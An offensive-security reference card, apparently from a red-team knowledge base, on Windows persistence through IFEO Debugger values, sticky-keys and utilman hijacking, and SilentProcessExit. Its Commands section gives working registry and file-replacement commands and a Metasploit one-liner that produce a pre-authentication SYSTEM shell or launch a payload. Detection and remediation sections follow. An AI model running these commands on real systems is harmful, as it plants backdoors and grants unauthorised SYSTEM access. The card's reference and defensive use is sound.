---
id: PERS-WINDOWS-IFEO-ACCESSIBILITY
title: "Image File Execution Options Debugger and Accessibility Features (Sticky Keys)"
category: persistence
attack: ["T1546.012", "T1546.008"]
platforms: ["windows"]
tags: ["ifeo", "sticky-keys", "sethc", "utilman", "silentprocessexit"]
tools: ["reg", "powershell", "takeown", "metasploit"]
risk: high
---
# Image File Execution Options Debugger and Accessibility Features (Sticky Keys)

> **ATT&CK:** T1546.012, T1546.008 · **Category:** Persistence · **Platforms:** windows · **OPSEC risk:** high

## Overview

Setting a 'Debugger' value on an executable under the Image File Execution Options (IFEO) registry key makes Windows launch that debugger instead of the target program. Pointing the accessibility binaries (sethc.exe sticky keys, utilman.exe, osk.exe) at cmd.exe yields a pre-authentication SYSTEM shell reachable from the logon/lock screen, including over RDP. The same IFEO mechanism, and its quieter SilentProcessExit sibling, can launch an arbitrary payload whenever a chosen program starts or exits. All variants require local admin to write HKLM.

## Commands

```bash
# Pressing Shift 5 times at the logon/lock screen (including over RDP) launches cmd.exe as SYSTEM — pre-auth SYSTEM shell.
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
# Ease-of-Access button / Win+U at the lock screen triggers it; osk.exe, magnify.exe, narrator.exe and displayswitch.exe work identically.
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
# Classic binary-replacement alternative to IFEO; same trigger but overwrites a WRP-protected system file.
takeown /f C:\Windows\System32\sethc.exe && icacls C:\Windows\System32\sethc.exe /grant administrators:F && copy /y C:\Windows\System32\cmd.exe C:\Windows\System32\sethc.exe
# Launches <PAYLOAD> whenever <TARGET>.exe starts — e.g. hooking a frequently-run tool for repeated execution.
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<TARGET>.exe" /v Debugger /t REG_SZ /d "C:\Windows\Temp\<PAYLOAD>.exe" /f
# SilentProcessExit variant: WerFault.exe launches MonitorProcess when <TARGET> exits — a quieter IFEO sibling.
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<TARGET>.exe" /v GlobalFlag /t REG_DWORD /d 512 /f && reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\<TARGET>.exe" /v ReportingMode /t REG_DWORD /d 1 /f && reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\<TARGET>.exe" /v MonitorProcess /t REG_SZ /d "C:\Windows\Temp\<PAYLOAD>.exe" /f
# Automates the sethc/utilman IFEO or binary-swap trick from an existing Meterpreter session.
msfconsole -q -x "use post/windows/manage/sticky_keys; set SESSION <ID>; run"
```

## Detection & OPSEC

writes to the IFEO and SilentProcessExit keys raise Sysmon EID 13 and are enumerated by Autoruns (Image Hijacks tab) and virtually every EDR — the sethc/utilman Debugger pattern is one of the oldest, most heavily signatured tricks. Binary replacement of sethc.exe/utilman.exe trips Windows Resource Protection and leaves a cmd.exe copy with a mismatched hash/signature detectable by sfc and FIM. At runtime, cmd.exe or powershell.exe parented by winlogon.exe at the lock screen is a glaring EDR detection, and reaching the lock screen pre-auth over RDP is itself logged. High detection: expect fast alerting anywhere monitoring exists.

## Remediation

Monitor the IFEO and SilentProcessExit registry paths for Debugger/MonitorProcess/GlobalFlag values, especially on the accessibility binaries (sethc, utilman, osk, magnify, narrator, displayswitch), and alert on any. File-integrity-monitor those executables in System32 and run sfc/DISM to detect replacement. Enforce Network Level Authentication (NLA) on RDP so the lock screen (and thus Shift-x5 / Win+U) cannot be reached before authenticating. Review with Autoruns, apply WDAC/AppLocker, enable registry and command-line auditing (Security 4688, Sysmon 1/13), and restrict local admin. Remediate by deleting the Debugger/SilentProcessExit values and restoring the original binaries from a trusted source.

## References

- https://attack.mitre.org/techniques/T1546/008/
- https://attack.mitre.org/techniques/T1546/012/
- https://learn.microsoft.com/en-us/windows-hardware/drivers/debugger/image-file-execution-options

